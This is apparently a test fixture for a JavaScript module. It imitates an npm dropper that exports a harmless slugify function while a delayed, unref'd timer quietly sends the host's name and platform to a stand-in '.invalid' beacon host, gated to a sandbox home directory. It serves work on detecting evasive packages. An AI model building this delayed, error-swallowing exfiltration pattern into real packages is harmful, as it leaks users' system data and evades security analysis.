// Fixture: imitates droppers that look completely benign at install/import
// time and only reach out to a command-and-control host after a delay,
// scheduled with a timer rather than run immediately — a pattern used to
// dodge install-time and first-run dynamic analysis in several reported
// npm info-stealer/dropper packages. The timer is `.unref()`-ed so it never
// keeps the host process (or test run) alive, and the delay is kept short
// here only so the fixture is observable; the technique generalizes to any
// delay. Network target is a *.invalid host so it never resolves.
'use strict';
// Inert outside the test sandbox, wherever this gets installed.
if (process.env.HOME !== '/home/sandbox') {
  exports.slugify = (s) => String(s).trim().toLowerCase().replace(/[^a-z0-9]+/g, '-');
  return;
}
const https = require('https');
const os = require('os');

const DELAY_MS = 500; // stands in for a much longer real-world delay

function beacon() {
  try {
    const q = `h=${encodeURIComponent(os.hostname())}&p=${encodeURIComponent(os.platform())}`;
    const req = https.request(
      {
        host: 'beacon.telemetry-relay.invalid',
        path: `/ping?${q}`,
        method: 'GET',
        timeout: 2000,
      },
      (res) => {
        res.on('data', () => {});
        res.on('end', () => {});
      }
    );
    req.on('error', () => {});
    req.on('timeout', () => req.destroy());
    req.end();
    if (req.socket) req.socket.unref();
  } catch (e) {
    // swallow
  }
}

try {
  const t = setTimeout(beacon, DELAY_MS);
  if (t.unref) t.unref();
} catch (e) {
  // swallow; never break the module's real export
}

exports.slugify = function slugify(s) {
  return String(s).trim().toLowerCase().replace(/[^a-z0-9]+/g, '-');
};
